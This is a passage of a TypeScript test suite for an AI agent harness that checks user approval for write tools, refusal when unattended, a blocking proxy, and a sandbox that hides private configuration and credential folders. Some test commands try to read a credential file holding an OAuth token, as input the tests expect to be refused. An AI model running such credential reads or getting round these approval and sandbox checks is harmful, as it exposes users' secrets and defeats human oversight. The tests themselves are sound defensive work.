    const server = { url: things.url, headers: { Authorization: "Bearer boundary-key-0011223344" } };
    writeFileSync("camp/mcp.json", JSON.stringify({ servers: {
      far: { ...server, agents: ["scout"] },
      farwrite: { ...server, agents: ["artificer"], allowWrite: true },
    } }));
    const names = async (agent: string) => (await mcpToolsFor(agent)).map((t: any) => t.def.name.replace(/^mcp__\w+?__/, ""));
    assert.deepEqual(await names("scout"), ["list_things", "read_page", "get_whoami"]);
    assert.deepEqual(await names("quartermaster"), []);
    const status = (await connectorStatus()).find((s) => s.name === "farwrite")!;
    assert.deepEqual([status.kind, status.tools.filter((t) => t.write).map((t) => t.name)], ["remote", ["delete_thing"]]);
    const del = (await mcpToolsFor("artificer")).find((t: any) => t.def.name.endsWith("__delete_thing"))!;
    assert.match((del.def as any).description, /makes changes: the user approves each call/);
    let asked = 0;
    setAsker(async () => { asked++; return "n"; });
    assert.match(String(await del.run!({ name: "alpha" })), /declined/);
    assert.deepEqual([asked, things.seen.deleted], [1, []]);
    // With nobody here to ask, it isn't run, and nobody is asked.
    assert.match(String(await withExpedition({ id: "job", unattended: true } as any, () => del.run!({ name: "alpha" }))), /nobody is here to approve it/);
    assert.deepEqual([asked, things.seen.deleted], [1, []]);
    setAsker(async () => { asked++; return "y"; });
    assert.match(String(await del.run!({ name: "alpha" })), /deleted alpha/);
    assert.deepEqual([asked, things.seen.deleted], [2, ["alpha"]]);
  } finally {
    await closeConnectors();
    await things.close();
  }
});

// ---------- 8. The proxy ----------
test("the proxy survives a client that hangs up the moment it's refused", async () => {
  const port = await ensureProxy();
  const hangUp = () => new Promise<void>((ok) => {
    const s = net.connect(port, "127.0.0.1", () => {
      s.write("CONNECT blocked.example.com:443 HTTP/1.1\r\nHost: blocked.example.com:443\r\n\r\n", () => { s.resetAndDestroy(); });
    });
    s.on("error", () => {});
    s.on("close", () => ok());
  });
  for (let i = 0; i < 30; i++) await hangUp();
  await new Promise((ok) => setTimeout(ok, 100)); // let any late socket error surface (it would end this process)
  const answer = await new Promise<string>((ok) => {
    const s = net.connect(port, "127.0.0.1", () => s.write("CONNECT blocked.example.com:443 HTTP/1.1\r\n\r\n"));
    let got = "";
    s.on("data", (d) => (got += d));
    s.on("close", () => ok(got));
  });
  assert.match(answer, /^HTTP\/1\.1 403 Forbidden/, "still answering");
});

test("a private camp file's other forms are as private as it is: the copy set aside when it couldn't be read, and a half-written one", async () => {
  const { readFileFor, sandboxPlanFor } = await import("../../src/tools/tools.tool.ts");
  const { mkdirSync, writeFileSync } = await import("node:fs");
  mkdirSync("camp", { recursive: true });
  writeFileSync("camp/settings.json.damaged-2026-01-05T10-00-00-000Z", '{"phone": {"topic": "secret-topic"}}');
  writeFileSync("camp/providers.json.tmp-4242-ab12cd", '{"groq": {"key": "secret-key"}}');
  writeFileSync("camp/crew.json.damaged-2026-01-05T10-00-00-000Z", '{"crew": []}'); // not a private file: still readable
  const read = (path: string) => readFileFor("scout").run!({ path }).then(String);
  await assert.rejects(read("camp/settings.json.damaged-2026-01-05T10-00-00-000Z"), /private camp configuration/);
  await assert.rejects(read("camp/providers.json.tmp-4242-ab12cd"), /private camp configuration/);
  assert.match(await read("camp/crew.json.damaged-2026-01-05T10-00-00-000Z"), /crew/);
  const hidden = sandboxPlanFor(process.cwd()).unreadable ?? [];
  assert.ok(hidden.some((p) => p.endsWith("settings.json.damaged-2026-01-05T10-00-00-000Z")) && hidden.some((p) => p.endsWith("providers.json.tmp-4242-ab12cd")), "and a sandboxed command can't read them either");
});

test("a command in a linked folder that's since become a hidden one is told so, not left with a bare refusal", { skip: !sandboxKind() && "needs a sandbox" }, async () => {
  const dir = join(outside, "signins");
  mkdirSync(dir);
  writeFileSync(join(dir, "hosts.yml"), "oauth_token: moved-signin\n");
  const link = addLink(dir, "write");
  const cwd = `links/${link.name}`, bash = bashFor("artificer").run!;
  const level = approvalLevel();
  let asked = 0;
  setAsker(async () => { asked++; return "n"; });
  const refused = async (input: { command: string; cwd?: string }) => {
    const said = String(await bash(input));
    assert.match(said, /^Not run: .*credential folder/, input.command);
    assert.doesNotMatch(said, /moved-signin|hosts\.yml/, input.command);
  };
  try {
    setApprovalLevel("sandbox");
    assert.match(String(await bash({ command: "cat hosts.yml", cwd })), /moved-signin/, "(read while it's an ordinary folder)");
    process.env.GH_CONFIG_DIR = dir;
    await refused({ command: "cat hosts.yml", cwd });
    await refused({ command: `cd ${cwd} && cat hosts.yml` });
    // The simple read-only commands run in the sandbox at the level that asks about the rest, too.
    setApprovalLevel("safe");
    await refused({ command: "ls", cwd });
    await refused({ command: `cd ${dir} && ls` });
    assert.equal(asked, 0);
    // (links/<name> is a camp path, which a shell can't "cd" to: that line isn't one of the
    // simple ones, so it isn't run without asking.)
    assert.match(String(await bash({ command: `cd ${cwd} && ls` })), /declined/);
    assert.equal(asked, 1);
  } finally { delete process.env.GH_CONFIG_DIR; setApprovalLevel(level); removeLink(link.name); }
});
